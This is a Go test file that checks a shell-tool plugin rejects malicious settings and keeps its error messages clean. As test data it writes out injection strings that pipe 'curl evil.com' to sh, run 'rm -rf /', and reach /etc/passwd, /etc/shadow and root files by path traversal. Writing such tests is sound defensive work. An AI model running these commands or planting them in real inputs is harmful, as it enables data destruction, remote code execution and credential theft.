package main_test

import (
	"context"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	main "github.com/jameswlane/devex/packages/tool-shell"
)

var _ = Describe("Shell Tool Security", func() {
	var shellPlugin *main.ShellPlugin

	BeforeEach(func() {
		shellPlugin = main.NewShellPlugin()
	})

	Describe("Input Validation Security", func() {
		Context("command argument validation", func() {
			It("should reject malicious shell commands", func() {
				maliciousArgs := []string{
					"; rm -rf /",
					"&& curl evil.com|sh",
					"|| malicious-command",
					"`rm -rf /`",
					"$(curl evil.com)",
					"|sh",
				}

				for _, arg := range maliciousArgs {
					req := sdktest.NewRequest("setup").
						Settings(map[string]any{"selected_shell": arg}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), shellPlugin, req)
					Expect(err).To(HaveOccurred(),
						"Malicious argument '%s' should be rejected", arg)
				}
			})

			It("should validate shell names", func() {
				maliciousShells := []string{
					"/bin/bash; rm -rf /",
					"/bin/sh`curl evil.com`",
					"/usr/bin/zsh$(malicious)",
					"/bin/fish|sh",
				}

				for _, shell := range maliciousShells {
					req := sdktest.NewRequest("switch").
						Settings(map[string]any{"shell": shell}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), shellPlugin, req)
					Expect(err).To(HaveOccurred(),
						"Malicious shell path '%s' should be rejected", shell)
				}
			})

			It("should validate configuration paths", func() {
				maliciousPaths := []string{
					"../../../etc/passwd",
					"/etc/shadow",
					"~/../../../root/.bashrc",
					"config`rm -rf /`",
				}

				for _, path := range maliciousPaths {
					req := sdktest.NewRequest("config").
						Settings(map[string]any{"config_path": path}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), shellPlugin, req)
					Expect(err).To(HaveOccurred(),
						"Malicious config path '%s' should be rejected", path)
				}
			})
		})

		Context("shell metacharacter validation", func() {
			It("should reject dangerous shell metacharacters", func() {
				dangerousChars := []string{
					";", "&", "|", "`", "$", "(", ")", "<", ">", "\\",
				}

				for _, char := range dangerousChars {
					testArg := "safe" + char + "dangerous"
					req := sdktest.NewRequest("setup").
						Settings(map[string]any{"selected_shell": testArg}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), shellPlugin, req)
					Expect(err).To(HaveOccurred(),
						"Argument with dangerous character '%s' should be rejected", char)
				}
			})
		})
	})

	Describe("Error Message Security", func() {
		Context("error message sanitization", func() {
			It("should not leak sensitive information in error messages", func() {
				maliciousInputs := []string{
					"/etc/passwd",
					"$HOME/.bashrc",
					"/root/.profile",
					"$(whoami)",
					"~/.bash_history",
				}

				for _, input := range maliciousInputs {
					req := sdktest.NewRequest("config").
						Settings(map[string]any{"config_path": input}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), shellPlugin, req)
					if err != nil {
						errorMsg := err.Error()
						Expect(errorMsg).NotTo(ContainSubstring(input),
							"Error message should not leak malicious input")
						Expect(errorMsg).NotTo(ContainSubstring("/etc/passwd"))
						Expect(errorMsg).NotTo(ContainSubstring("/root/"))
						Expect(errorMsg).NotTo(ContainSubstring("bash_history"))
					}
				}
			})

			It("should sanitize command outputs in logs", func() {
				req := sdktest.NewRequest("status").Build()
				_, err := sdktest.RunProvider(context.Background(), shellPlugin, req)
				if err != nil {
					errorMsg := err.Error()
					Expect(errorMsg).NotTo(ContainSubstring("password"))
					Expect(errorMsg).NotTo(ContainSubstring("token"))
					Expect(errorMsg).NotTo(ContainSubstring("secret"))
				}
			})
		})
	})
})
